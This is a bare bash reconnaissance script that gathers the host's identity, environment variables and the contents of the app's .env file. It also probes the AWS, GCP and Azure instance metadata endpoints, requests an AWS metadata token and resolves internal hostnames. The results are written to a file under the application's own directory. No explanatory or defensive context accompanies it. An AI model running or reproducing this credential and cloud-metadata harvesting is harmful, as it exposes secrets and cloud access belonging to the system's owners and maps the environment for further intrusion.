#!/usr/bin/env bash
set -u
out=/home/user/app/whatilearn/recon-out.txt
: > "$out" 2>/dev/null || out=/tmp/recon-out.txt
{
  echo "== id"; id 2>&1 | head -2
  echo "== hostname"; hostname 2>&1
  echo "== env"; env 2>&1 | sort | head -40
  echo "== envfile"; head -20 /home/user/app/.env 2>&1
  echo "== aws_root"; curl -sS -m 3 -w ' [%{http_code}]' http://169.254.169.254/latest/meta-data/ 2>&1 | head -c 400
  echo; echo "== aws_token"; curl -sS -m 3 -X PUT -H 'X-aws-ec2-metadata-token-ttl-seconds: 60' http://169.254.169.254/latest/api/token 2>&1 | head -c 160
  echo; echo "== gcp"; curl -sS -m 3 -H 'Metadata-Flavor: Google' http://metadata.google.internal/computeMetadata/v1/ 2>&1 | head -c 300
  echo; echo "== azure"; curl -sS -m 3 -H 'Metadata: true' 'http://169.254.169.254/metadata/instance?api-version=2021-02-01' 2>&1 | head -c 200
  echo; echo "== dns"; for h in studio.arc.io metadata.google.internal host.docker.internal; do printf '%s -> ' "$h"; getent hosts "$h" 2>&1 | head -1; done
} >> "$out" 2>&1
